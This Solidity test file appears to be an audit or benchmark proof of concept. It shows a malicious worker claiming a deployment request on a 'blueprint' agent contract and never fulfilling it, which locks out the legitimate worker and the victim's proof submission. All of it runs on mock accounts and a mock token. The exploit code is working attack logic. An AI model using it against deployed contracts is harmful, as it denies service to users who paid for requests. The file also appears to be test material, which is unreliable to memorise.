// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_108_L09_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant LEGIT_WORKER = address(0x1234);
    address internal constant ATTACKER = address(0xBAD);

    function _createRequest(bytes32 pid) internal returns (bytes32 reqID) {
        vm.prank(VICTIM);
        reqID = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "serverURL", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Setup payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves protocol
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Two fresh unclaimed deployment requests
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _createRequest(pid1);
        bytes32 req2 = _createRequest(pid2);

        _attacker(ATTACKER);

        // BEFORE: legitimate worker claims request 1 successfully
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legitimate claim before attack failed");

        // ATTACK: malicious worker claims request 2 and never fulfills it
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // AFTER: legitimate worker cannot claim the fresh request 2
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legitimate claim after attack should revert (DoS)");

        // Third party cannot submit proof for attacker-claimed request
        vm.prank(VICTIM);
        vm.expectRevert("Wrong worker address");
        blueprint.submitProofOfDeployment(pid2, req2, "proof");
    }
}
